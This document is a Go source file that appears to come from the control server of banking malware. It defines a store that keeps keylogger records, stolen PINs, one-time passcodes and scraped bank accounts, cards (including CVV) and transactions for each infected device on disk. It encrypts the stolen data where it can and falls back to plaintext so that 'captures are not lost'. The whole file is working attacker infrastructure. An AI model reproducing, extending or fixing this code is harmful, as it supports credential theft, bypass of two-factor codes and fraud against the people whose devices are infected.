package main

import (
	"encoding/json"
	"os"
	"path/filepath"
	"sync"
)

const (
	maxKeylogPersist     = 1000
	maxPinsPersist       = 100
	maxOtpsPersist       = 200
	maxBankScrapePersist = 100
)

// GrabStore persists keylog, pins, OTPs, and bank scrapes per device to disk.
// Each kind is stored in data/<kind>_<uid>.json.
// Saves are async so they never block hub.mu, but each key has a single ordered
// writer: a later save can never be overwritten by an earlier one that happened
// to acquire the lock first. Deletes use the same queue.
type GrabStore struct {
	queues sync.Map // "uid/kind" -> *grabQueue
	// write is replaceable in tests to inject a barrier before the file write.
	write func(path string, v any)
}

type grabQueue struct {
	mu      sync.Mutex
	running bool
	pending *grabJob
}

type grabJob struct {
	fn func()
}

func NewGrabStore() *GrabStore { return &GrabStore{} }

// DeleteDevice removes all persisted data for the given uid.
func (g *GrabStore) DeleteDevice(uid string) {
	for _, kind := range []string{"keylog", "pins", "otps", "banksc"} {
		kind := kind
		g.enqueue(uid, kind, func() { _ = os.Remove(grabFilePath(uid, kind)) })
	}
}

func (g *GrabStore) queue(uid, kind string) *grabQueue {
	v, _ := g.queues.LoadOrStore(uid+"/"+kind, &grabQueue{})
	return v.(*grabQueue)
}

// enqueue replaces any not-yet-started job for the key (a full snapshot makes
// the intermediate one obsolete) and starts the writer when it is idle.
func (g *GrabStore) enqueue(uid, kind string, fn func()) {
	q := g.queue(uid, kind)
	q.mu.Lock()
	q.pending = &grabJob{fn: fn}
	if !q.running {
		q.running = true
		go g.drain(q)
	}
	q.mu.Unlock()
}

func (g *GrabStore) drain(q *grabQueue) {
	for {
		q.mu.Lock()
		job := q.pending
		q.pending = nil
		if job == nil {
			q.running = false
			q.mu.Unlock()
			return
		}
		q.mu.Unlock()
		job.fn()
	}
}

func (g *GrabStore) writeJSON(path, aad string, v any) {
	if g.write != nil {
		g.write(path, v)
		return
	}
	writeGrabJSONEnc(path, aad, v)
}

func grabAAD(uid, kind string) string { return kind + ":" + uid }

func grabFilePath(uid, kind string) string {
	return filepath.Join("data", kind+"_"+uid+".json")
}

func writeGrabJSON(path string, v any) {
	data, err := json.Marshal(v)
	if err != nil {
		return
	}
	tmp := path + ".tmp"
	if os.WriteFile(tmp, data, 0600) == nil {
		_ = os.Chmod(path, 0600)
		_ = os.Rename(tmp, path)
	}
}

// writeGrabJSONEnc encrypts card/key data at rest with the installation key.
// It falls back to plaintext when the key is unavailable so captures are not
// lost; the loader accepts both envelopes and the legacy plaintext array.
func writeGrabJSONEnc(path, aad string, v any) {
	plain, err := json.Marshal(v)
	if err != nil {
		return
	}
	data := plain
	if key, kerr := loadSmsKey(); kerr == nil {
		if env, eerr := encryptSms(key, aad, plain); eerr == nil {
			data = env
		}
	}
	tmp := path + ".tmp"
	if os.WriteFile(tmp, data, 0600) == nil {
		_ = os.Chmod(path, 0600)
		_ = os.Rename(tmp, path)
	}
}

func readGrabJSON(path, aad string, v any) bool {
	data, err := os.ReadFile(path)
	if err != nil {
		return false
	}
	if len(data) > 0 && data[0] == '{' {
		key, kerr := loadSmsKey()
		if kerr != nil {
			return false
		}
		plain, derr := decryptSms(key, aad, data)
		if derr != nil {
			return false
		}
		data = plain
	}
	return json.Unmarshal(data, v) == nil
}

// Keylog ----------------------------------------------------------------

func (g *GrabStore) LoadKeylog(uid string) []KeylogRecord {
	q := g.queue(uid, "keylog")
	q.mu.Lock()
	defer q.mu.Unlock()
	var out []KeylogRecord
	readGrabJSON(grabFilePath(uid, "keylog"), grabAAD(uid, "keylog"), &out)
	return out
}

func (g *GrabStore) SaveKeylog(uid string, recs []KeylogRecord) {
	cp := make([]KeylogRecord, len(recs))
	copy(cp, recs)
	g.enqueue(uid, "keylog", func() {
		if len(cp) > maxKeylogPersist {
			cp = cp[:maxKeylogPersist]
		}
		g.writeJSON(grabFilePath(uid, "keylog"), grabAAD(uid, "keylog"), cp)
	})
}

// Pins ------------------------------------------------------------------

func (g *GrabStore) LoadPins(uid string) []PinRecord {
	q := g.queue(uid, "pins")
	q.mu.Lock()
	defer q.mu.Unlock()
	var out []PinRecord
	readGrabJSON(grabFilePath(uid, "pins"), grabAAD(uid, "pins"), &out)
	return out
}

func (g *GrabStore) SavePins(uid string, recs []PinRecord) {
	cp := make([]PinRecord, len(recs))
	copy(cp, recs)
	g.enqueue(uid, "pins", func() {
		if len(cp) > maxPinsPersist {
			cp = cp[:maxPinsPersist]
		}
		g.writeJSON(grabFilePath(uid, "pins"), grabAAD(uid, "pins"), cp)
	})
}

// OTPs ------------------------------------------------------------------

func (g *GrabStore) LoadOtps(uid string) []OtpRecord {
	q := g.queue(uid, "otps")
	q.mu.Lock()
	defer q.mu.Unlock()
	var out []OtpRecord
	readGrabJSON(grabFilePath(uid, "otps"), grabAAD(uid, "otps"), &out)
	return out
}

func (g *GrabStore) SaveOtps(uid string, recs []OtpRecord) {
	cp := make([]OtpRecord, len(recs))
	copy(cp, recs)
	g.enqueue(uid, "otps", func() {
		if len(cp) > maxOtpsPersist {
			cp = cp[:maxOtpsPersist]
		}
		g.writeJSON(grabFilePath(uid, "otps"), grabAAD(uid, "otps"), cp)
	})
}

// BankScrapes -----------------------------------------------------------

func (g *GrabStore) LoadBankScrapes(uid string) []BankScrapeRecord {
	q := g.queue(uid, "banksc")
	q.mu.Lock()
	defer q.mu.Unlock()
	var out []BankScrapeRecord
	readGrabJSON(grabFilePath(uid, "banksc"), grabAAD(uid, "banksc"), &out)
	return out
}

// cloneBankScrapes deep-copies the nested slices: the hub keeps mutating the
// in-memory record (card balances/CVV) while the async writer marshals it.
func cloneBankScrapes(recs []BankScrapeRecord) []BankScrapeRecord {
	cp := make([]BankScrapeRecord, len(recs))
	for i, r := range recs {
		cp[i] = r
		cp[i].Accounts = append([]BankAccount(nil), r.Accounts...)
		cp[i].Cards = append([]BankCard(nil), r.Cards...)
		cp[i].Transactions = append([]BankTransaction(nil), r.Transactions...)
	}
	return cp
}

func (g *GrabStore) SaveBankScrapes(uid string, recs []BankScrapeRecord) {
	cp := cloneBankScrapes(recs)
	g.enqueue(uid, "banksc", func() {
		if len(cp) > maxBankScrapePersist {
			cp = cp[:maxBankScrapePersist]
		}
		g.writeJSON(grabFilePath(uid, "banksc"), grabAAD(uid, "banksc"), cp)
	})
}
